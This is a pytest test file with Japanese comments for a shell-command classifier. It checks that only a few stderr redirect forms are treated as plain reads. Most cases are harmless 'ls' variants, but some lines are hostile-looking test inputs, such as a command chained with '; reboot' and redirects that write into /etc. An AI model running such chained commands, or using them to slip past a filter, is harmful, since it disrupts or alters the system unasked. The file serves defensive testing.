# ---- REQ-41：読み取りに許すのは 2>/dev/null・2> /dev/null・2>&1 だけ。ほかのリダイレクトは、今までどおり読み取りにならない ----
# （期待する分類は、REQ-41 の前の結果と同じ。「変更」か、展開があれば「わからない」）
STDERR_NOT_ALLOWED = [
    # 依頼書の「今のまま」の形
    ("ls x >/dev/null", C),
    ("ls x 1>/dev/null", C),
    ("ls x &>/dev/null", C),
    ("ls x 2>>/dev/null", C),
    ("ls x 2>/tmp/x", C),
    ("ls x 2>&3", C),
    ("ls x 3>&1", C),
    ("ls x >&2", C),
    ("ls x 2>/dev/null2", C),
    ("ls x 2>/dev/nullx", C),
    ("ls x 2>/dev//null", C),
    ('ls x 2>"/dev/null"', C),
    ("ls x 2>'/dev/null'", C),
    ("ls x 2>/dev/\\null", C),
    # 計画で足した形
    ("ls x 2>& 1", C),
    ("ls x 2>&1x", C),
    ('ls x 2>&"1"', C),
    ("ls x 2>&-", C),
    ("ls x 02>/dev/null", C),
    ("ls x 2>|/dev/null", C),
    ("ls x 2>/dev/null{,x}", C),
    ("ls x 2>/dev/nul*", C),
    ("ls x 2>/dev/nul?", C),
    ("ls x 2>$N", U),
    ("ls x 2>${N}", U),
    ("ls x x2>/dev/null", C),
    ("ls x 2 >/dev/null", C),
    ("ls x >/dev/null 2>&1", C),
    # 組み合わせ：許す形が前や後ろにあっても、ほかの記号は効く
    ("ls x 2>/dev/null; reboot", D),
    ("cat f 2>&1 > /tmp/x", C),
    ("ls x 2>/dev/null > /etc/x", D),
    ("ls x 2>/dev/null >> /tmp/x", C),
    ("2>/dev/null > /tmp/x", C),
    ("ls x 2>&1 | tee /tmp/x", C),
]


@pytest.mark.parametrize(("line", "category"), STDERR_NOT_ALLOWED, ids=[case[0] for case in STDERR_NOT_ALLOWED])
def test_a_redirect_other_than_the_two_allowed_forms_is_not_a_plain_read(line, category):
    result = run(line)
    assert result.category is category, [r.text for r in result.reasons]
    assert result.category is not R


def test_the_allowed_forms_are_not_counted_as_a_redirect_but_everything_else_is_judged_the_same():
    for line, category in (("ls x 2>/dev/null; reboot", D), ("cat f 2>&1 > /tmp/x", C), ("ls x 2>/dev/null > /etc/x", D)):
        assert run(line).category is category
        # 許す形を取り除いた行と、分類も印も同じ
        plain = run(line.replace(" 2>/dev/null", "").replace(" 2>&1", ""))
        assert (run(line).category, run(line).marks) == (plain.category, plain.marks), line
